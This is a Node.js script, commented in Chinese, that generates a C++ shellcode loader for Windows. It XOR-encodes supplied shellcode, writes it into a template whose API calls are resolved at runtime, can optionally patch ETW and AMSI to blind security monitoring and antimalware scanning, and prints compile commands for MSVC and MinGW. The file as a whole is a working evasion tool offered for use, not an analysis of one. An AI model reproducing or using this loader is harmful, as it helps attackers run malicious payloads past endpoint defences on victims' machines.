#!/usr/bin/env node
// evasion_loader.mjs — 生成可编译 C++ loader（XOR payload + 动态解析 API + ETW/AMSI patch 可选）
// 用法: node evasion_loader.mjs --out loader.cpp [--shellcode-hex sc.hex|--shellcode-bin sc.bin] [--key 0x5A] [--patch-etw] [--patch-amsi]
import { readFileSync, writeFileSync, existsSync, mkdirSync } from "node:fs"; import { dirname, resolve } from "node:path"; import { fileURLToPath } from "node:url";
const argv = process.argv.slice(2); const flags = {};
for (let i = 0; i < argv.length; i++) if (argv[i].startsWith("--")) flags[argv[i].slice(2)] = (i + 1 < argv.length && !argv[i + 1].startsWith("--")) ? argv[++i] : true;
if (flags.help || !flags.out) { console.error("usage: --out loader.cpp [--shellcode-hex file.hex|--shellcode-bin file.bin] [--key 0x5A] [--patch-etw] [--patch-amsi]"); process.exit(flags.help ? 0 : 2); }
const key = Number(flags.key || 0x5A) & 0xff;
let sc = Buffer.from([0x90]);
if (flags["shellcode-bin"]) sc = readFileSync(String(flags["shellcode-bin"]));
else if (flags["shellcode-hex"]) { let h = readFileSync(String(flags["shellcode-hex"]), "utf8").replace(/[^0-9a-fA-F]/g, ""); if (h.startsWith("fc")) {} sc = Buffer.from(h, "hex"); }
else if (flags.shellcode) { const h = String(flags.shellcode).replace(/[^0-9a-fA-F]/g, ""); sc = Buffer.from(h, "hex"); }
const enc = Buffer.from(sc); for (let i = 0; i < enc.length; i++) enc[i] ^= key;
const arr = Array.from(enc).map((b) => "0x" + b.toString(16).padStart(2, "0")).join(",");
const tplPath = fileURLToPath(new URL("../../templates/evasion_loader.cpp", import.meta.url));
let src = readFileSync(tplPath, "utf8");
src = src.replace("__XOR_KEY__", "0x" + key.toString(16).padStart(2, "0")).replace("__PAYLOAD__", "{ " + arr + " }").replace("__PATCH_ETW__", flags["patch-etw"] ? "1" : "0").replace("__PATCH_AMSI__", flags["patch-amsi"] ? "1" : "0");
const out = resolve(String(flags.out)); mkdirSync(dirname(out), { recursive: true }); writeFileSync(out, src, "utf8");
console.log(JSON.stringify({ ok: true, out, shellcodeBytes: sc.length, xorKey: "0x" + key.toString(16).padStart(2, "0"), patchETW: !!flags["patch-etw"], patchAMSI: !!flags["patch-amsi"], build: { msvc: `cl /O2 /MT /EHsc "${out}" /Fe:loader.exe`, mingw: `x86_64-w64-mingw32-g++ -O2 -static -o loader.exe "${out}"` } }, null, 2));
